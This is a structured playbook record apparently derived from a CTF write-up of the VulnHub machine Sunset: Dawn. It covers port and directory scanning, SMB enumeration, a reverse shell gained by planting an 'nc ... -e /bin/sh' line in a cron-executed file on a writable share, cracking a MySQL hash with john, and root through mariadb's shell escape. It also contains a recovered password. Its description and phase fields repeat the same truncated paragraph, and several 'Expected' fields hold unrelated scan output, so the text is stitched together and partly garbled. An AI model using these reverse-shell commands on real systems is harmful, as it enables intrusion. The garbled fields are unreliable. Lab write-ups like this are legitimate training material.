# Sunset: Dawn

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B53654FAFE4E6B13`
> Repository: ChrisPritchard/ctf-writeups
> Original path: vulnhub/03-sunset-dawn.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/vulnhub/03-sunset-dawn.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

I used netdiscover to find the machine - it was PCS Systemtechnik GmbH on the local network again. Running a nmap -T4 -A -v against the machine resulted in: I ran dirb and nikto on the web site, but they found little: The log folder contained auth, daemon, error and management .log files. Only the management file could be read (the others returned a 403): Config: Printing events (colored=true): processes=true | file-system-events=false ||| Scannning for processes every 100ms and on inotify events ||| Watching directories: [/usr /tmp /etc /home /var /opt] (recursive) | [] (non-recursive) Draining file system events due to startup... dirb running with its default list found the logs folder. Wh

## Concept

I used netdiscover to find the machine - it was PCS Systemtechnik GmbH on the local network again. Running a nmap -T4 -A -v against the machine resulted in: I ran dirb and nikto on the web site, but they found little: The log folder contained auth, daemon, error and management .log files. Only the management file could be read (the others returned a 403): Config: Printing events (colored=true): processes=true | file-system-events=false ||| Scannning for processes every 100ms and on inotify events ||| Watching directories: [/usr /tmp /etc /home /var /opt] (recursive) | [] (non-recursive) Draining file system events due to startup... dirb running with its default list found the logs folder. Wh

## Objective

Reproduce the documented solution for Sunset: Dawn and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Initial reconnaissance
- Initial reconnaissance (command 2)
- SMB
- management.log and reverse shell

## Tools

nmap, dirb, nikto, wget, netcat, python, file, john, smbclient

## Phases

### recon: Initial reconnaissance

I used netdiscover to find the machine - it was PCS Systemtechnik GmbH on the local network again. Running a nmap -T4 -A -v against the machine resulted in: I ran dirb and nikto on the web site, but they found little: The log folder contained auth, daemon, error and management .log files. Only the management file could be read (the others returned a 403): Config: Printing events (colored=true): processes=true | file-system-events=false ||| Scannning for processes every 100ms and on inotify event

Documented artifact:
- Nikto v2.1.6
---------------------------------------------------------------------------
+ Target IP:          {target_ip}
+ Target Hostname:    {target_ip}
+ Target Port:        80
+ Start Time:         2020-03-14 01:25:02 (GMT-4)
---------------------------------------------------------------------------
+ Server: Apache/2.4.38 (Debian)
+ The anti-clickjacking X-Frame-Options header is not present.
+ The X-XSS-Protection header is not defined. This header can hint to the user agent to protect against some forms of XSS
+ The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type                                   
+ No CGI Directories found (use '-C all' to force check all possible dirs)                                                                                                                  
+ Server may leak inodes via ETags, header found with file /, inode: 31

**Expected:** PORT     STATE SERVICE     VERSION
80/tcp   open  http        Apache httpd 2.4.38 ((Debian))
| http-methods: 
|_  Supported Methods: GET POST OPTIONS HEAD
|_http-server-header: Apache/2.4.38 (Debian)
|_http-title: Site doesn't have a title (text/html).
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 4.9.5-Debian (workgroup: WORKGROUP)
3306/tcp open  mysql       MySQL 5.5.5-10.3.15-MariaDB-1
| mysql-info: 
|   Protocol: 10
|   Version: 5.5.5-10.3.15-MariaDB-1
|   Thread ID: 13
|   Capabilities flags: 63486
|   Some Capabilities: SupportsLoadDataLocal, Support41Auth, SupportsCompression, IgnoreSigpipes, Speaks41ProtocolNew, Speaks41ProtocolOld, ODBCClient, InteractiveClient, FoundRows, SupportsTransactions, IgnoreSpaceBeforeParenthesis, DontAllowDatabaseTableColumn, ConnectWithDatabase, LongColumnFlag, SupportsMultipleStatments, SupportsMultipleResults, SupportsAuthPlugins
|   Status: Autocommit
|   Salt: cAY~.f;3.*'%%*@G"p1A
|

### recon: Initial reconnaissance (command 2)

I used netdiscover to find the machine - it was PCS Systemtechnik GmbH on the local network again. Running a nmap -T4 -A -v against the machine resulted in: I ran dirb and nikto on the web site, but they found little: The log folder contained auth, daemon, error and management .log files. Only the management file could be read (the others returned a 403): Config: Printing events (colored=true): processes=true | file-system-events=false ||| Scannning for processes every 100ms and on inotify event

Documented artifact:
---- Scanning URL: http://{target_ip}/ ----
==> DIRECTORY: http://{target_ip}/cctv/                                                                                                                                                  
==> DIRECTORY: http://{target_ip}/logs/                                                                                                                                                  
+ http://{target_ip}/server-status (CODE:403|SIZE:301)                                                                                                                                   
                                                                                                                                                                                           
---- Entering directory: http://{target_ip}/cctv/ ----
(!) WARNING: All responses for this directory seem to be CODE = 403.

**Expected:** PORT     STATE SERVICE     VERSION
80/tcp   open  http        Apache httpd 2.4.38 ((Debian))
| http-methods: 
|_  Supported Methods: GET POST OPTIONS HEAD
|_http-server-header: Apache/2.4.38 (Debian)
|_http-title: Site doesn't have a title (text/html).
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 4.9.5-Debian (workgroup: WORKGROUP)
3306/tcp open  mysql       MySQL 5.5.5-10.3.15-MariaDB-1
| mysql-info: 
|   Protocol: 10
|   Version: 5.5.5-10.3.15-MariaDB-1
|   Thread ID: 13
|   Capabilities flags: 63486
|   Some Capabilities: SupportsLoadDataLocal, Support41Auth, SupportsCompression, IgnoreSigpipes, Speaks41ProtocolNew, Speaks41ProtocolOld, ODBCClient, InteractiveClient, FoundRows, SupportsTransactions, IgnoreSpaceBeforeParenthesis, DontAllowDatabaseTableColumn, ConnectWithDatabase, LongColumnFlag, SupportsMultipleStatments, SupportsMultipleResults, SupportsAuthPlugins
|   Status: Autocommit
|   Salt: cAY~.f;3.*'%%*@G"p1A
|

### analysis: SMB

There are two smb shares visible via nmap. I ran smbclient -L to see the following: The print share could not be accessed, the ITDEPT share was empty, and the IPC dir allowed access but no commands. I tried creating a reverse shell via the logon command (logon "/=nc 4444 -e /bin/bash") but it didn't work. Felt a bit stuck at this point.

Documented artifact:
Enter WORKGROUP\root's password: 

        <REDACTED_SECRET>       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        ITDEPT          Disk      PLEASE DO NOT REMOVE THIS SHARE. IN CASE YOU ARE NOT AUTHORIZED TO USE THIS SYSTEM LEAVE IMMEADIATELY.
        IPC$            IPC       IPC Service (Samba 4.9.5-Debian)

### exploitation: management.log and reverse shell

I wget/catted the management log file again, and found a mass of entries. Including this: So I put nc {target_ip} 7777 -e /bin/sh into a file called product control, then uploaded it to the smb drive. Half a minute later I had a reverse shell as dawn. I used python -c "import pty;pty.spawn('/bin/bash');" to get a better interface.

Documented artifact:
2020/03/14 22:41:01 CMD: UID=1000 PID=679    | /bin/sh -c /home/dawn/ITDEPT/product-control 
2020/03/14 22:41:01 CMD: UID=0    PID=676    | /bin/sh -c chmod 777 /home/dawn/ITDEPT/web-control

### analysis: mysql creds

sudo -l showed dawn had access to mysql, however sudo running this still gave access denied on the database with no password. I floated around and opened the bash history for dawn, finding lots of stuff including: Taking that hash to kali and cracking it with sudo john --wordlist=/usr/share/wordlists/rockyou.txt mysqlpwd.txt returned onii-chan29.

```bash
echo "$1$$bOKpT2ijO.XcGlpjgAup9/"
sudo -l
su
sudo -l
sudo mysql -u root -p
```

**Expected:** showed dawn had access to mysql, however sudo running this still gave access denied on the database with no password.

### privilege_escalation: mariaDB privesc and win

The above password worked on mysql, which dropped me into the mariadb client. Poking around in the database didn't do too much for me, so I investigated running commands. ! bash is the common syntax, but thats for the newer mysql client. For mariadb, the syntax is \! bash;, which dropped me to a root shell! Catting the flag under /root returned: Reading other readups typically showed they found dawn could also access zsh as root, and so just ran that. I think my mariadb approach was more fun :)

Documented artifact:
Hello! whitecr0wz here. I would like to congratulate and thank you for finishing the ctf, however, there is another way of getting a shell(very similar though). Also, 4 other methods are available for rooting this box!

<REDACTED_FLAG>

**Expected:** returned: Reading other readups typically showed they found dawn could also access zsh as root, and so just ran that.

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `vulnhub/03-sunset-dawn.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/vulnhub/03-sunset-dawn.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
